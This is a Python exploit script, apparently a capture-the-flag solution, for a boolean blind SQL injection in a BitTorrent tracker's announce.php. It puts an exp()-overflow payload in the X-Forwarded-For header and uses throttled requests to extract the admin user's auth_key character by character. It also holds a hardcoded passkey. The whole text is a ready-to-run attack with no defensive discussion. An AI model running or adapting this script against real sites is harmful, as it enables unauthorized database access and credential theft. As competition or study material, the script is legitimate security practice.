#!/usr/bin/env python3
# PTer：announce.php 布尔盲注（exp 溢出）
import time, requests

URL = "http://pter.qwb.local/"
PASSKEY = "0ef547977bb67b8fdf34dbba8ac28efa"
COOKIE = "<your c_secure_pass>"
HASH20 = bytes.fromhex("2cefbfbd6a5f5227efbfbdefbfbd6befbfbd4aef")

sess = requests.Session()
sess.cookies.set("c_secure_pass", COOKIE)

def announce(cond):
    time.sleep(5)                                  # 节流
    payload = f"' or exp(710-( {cond} )) and '"
    r = sess.post(URL + "announce.php", params={
        "info_hash": HASH20, "peer_id": HASH20,
        "port": "80", "downloaded": "1", "uploaded": "1", "left": "1",
        "passkey": PASSKEY, "event": "stopped",
    }, headers={"User-Agent": "uTorrent/3000",
                "X-FORWARDED-FOR": payload,
                "Host": "pter.qwb.local"})
    return r.status_code == 200

def dump():
    ans = ""
    for _ in range(33):
        for c in "1234567890abcdef-":
            q = (f"select length(auth_key) from users "
                 f"where auth_key like '{ans}{c}%' and id=1 union select 0 limit 1")
            if announce(q):
                ans += c
                print(ans, flush=True)
                break
    return ans

if __name__ == "__main__":
    print("admin auth_key =", dump())
